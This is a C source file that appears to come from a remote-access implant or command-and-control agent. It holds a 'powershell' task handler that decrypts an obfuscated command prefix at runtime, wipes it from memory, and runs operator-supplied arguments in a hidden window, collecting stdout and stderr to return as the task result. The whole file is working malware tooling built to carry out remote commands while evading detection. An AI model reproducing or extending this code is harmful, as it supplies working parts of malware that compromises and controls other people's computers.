#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

int cmd_powershell(const task_t *task, task_result_t *result, char *cwd) {
    if (task->num_args < 1 || !task->args[0]) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("No command specified");
        return -1;
    }

    // Build command line with decrypted prefix
    char prefix[128];
    obf_decrypt_to(OBF_PS_PREFIX, prefix, sizeof(prefix));
    size_t cmd_len = strlen(prefix);
    for (uint32_t i = 0; i < task->num_args; i++)
        cmd_len += strlen(task->args[i]) + 1;

    char *cmdline = (char *)malloc(cmd_len + 1);
    if (!cmdline) { obf_wipe(prefix, sizeof(prefix)); result->error_code = -1; return -1; }

    int pos = snprintf(cmdline, cmd_len + 1, "%s", prefix);
    obf_wipe(prefix, sizeof(prefix));
    for (uint32_t i = 0; i < task->num_args; i++) {
        pos += snprintf(cmdline + pos, cmd_len + 1 - (size_t)pos, "%s", task->args[i]);
        if (i < task->num_args - 1 && (size_t)pos < cmd_len)
            pos += snprintf(cmdline + pos, cmd_len + 1 - (size_t)pos, " ");
    }

    // Create pipes for stdout/stderr
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE stdout_read = NULL, stdout_write = NULL;
    HANDLE stderr_read = NULL, stderr_write = NULL;

    if (!CreatePipe(&stdout_read, &stdout_write, &sa, 0)) {
        free(cmdline);
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to create stdout pipe");
        return -1;
    }
    if (!CreatePipe(&stderr_read, &stderr_write, &sa, 0)) {
        CloseHandle(stdout_read);
        CloseHandle(stdout_write);
        free(cmdline);
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to create stderr pipe");
        return -1;
    }

    SetHandleInformation(stdout_read, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(stderr_read, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = stdout_write;
    si.hStdError = stderr_write;
    si.hStdInput = NULL;

    BOOL created = CreateProcessA(
        NULL, cmdline, NULL, NULL, TRUE,
        CREATE_NO_WINDOW, NULL, cwd[0] ? cwd : NULL,
        &si, &pi
    );

    free(cmdline);
    CloseHandle(stdout_write);
    CloseHandle(stderr_write);

    if (!created) {
        CloseHandle(stdout_read);
        CloseHandle(stderr_read);
        result->success = false;
        result->error_code = GetLastError();
        result->error_message = _strdup("Failed to create process");
        return -1;
    }

    // Read stdout BEFORE waiting — avoids pipe-buffer deadlock when
    // the child produces more output than the anonymous pipe can hold.
    size_t output_cap = 4096;
    size_t output_len = 0;
    char *output = (char *)malloc(output_cap);
    if (!output) {
        CloseHandle(stdout_read);
        CloseHandle(stderr_read);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return -1;
    }

    DWORD bytes_read;
    while (ReadFile(stdout_read, output + output_len,
                    (DWORD)(output_cap - output_len - 1), &bytes_read, NULL) && bytes_read > 0) {
        output_len += bytes_read;
        if (output_len + 1024 >= output_cap) {
            output_cap *= 2;
            char *new_out = (char *)realloc(output, output_cap);
            if (!new_out) break;
            output = new_out;
        }
    }

    // Read stderr and append
    while (ReadFile(stderr_read, output + output_len,
                    (DWORD)(output_cap - output_len - 1), &bytes_read, NULL) && bytes_read > 0) {
        output_len += bytes_read;
        if (output_len + 1024 >= output_cap) {
            output_cap *= 2;
            char *new_out = (char *)realloc(output, output_cap);
            if (!new_out) break;
            output = new_out;
        }
    }

    output[output_len] = '\0';

    // Now wait for process exit (pipe EOF means child closed its handles)
    // Cast to uint64_t before multiplying to prevent 32-bit overflow,
    // then cap at UINT32_MAX (maximum DWORD value for WaitForSingleObject).
    DWORD timeout_ms;
    if (task->timeout > 0) {
        uint64_t ms64 = (uint64_t)task->timeout * 1000;
        timeout_ms = (ms64 > UINT32_MAX) ? UINT32_MAX : (DWORD)ms64;
    } else {
        timeout_ms = 60000;
    }
    DWORD wait = WaitForSingleObject(pi.hProcess, timeout_ms);

    if (wait == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 1000);
    }

    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);

    CloseHandle(stdout_read);
    CloseHandle(stderr_read);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    result->success = (exit_code == 0 && wait != WAIT_TIMEOUT);
    result->output = output;
    result->data = NULL;
    result->data_len = 0;
    result->error_code = (int32_t)exit_code;
    result->error_message = NULL;
    if (wait == WAIT_TIMEOUT) {
        result->error_message = _strdup("Command timed out");
    }

    return 0;
}
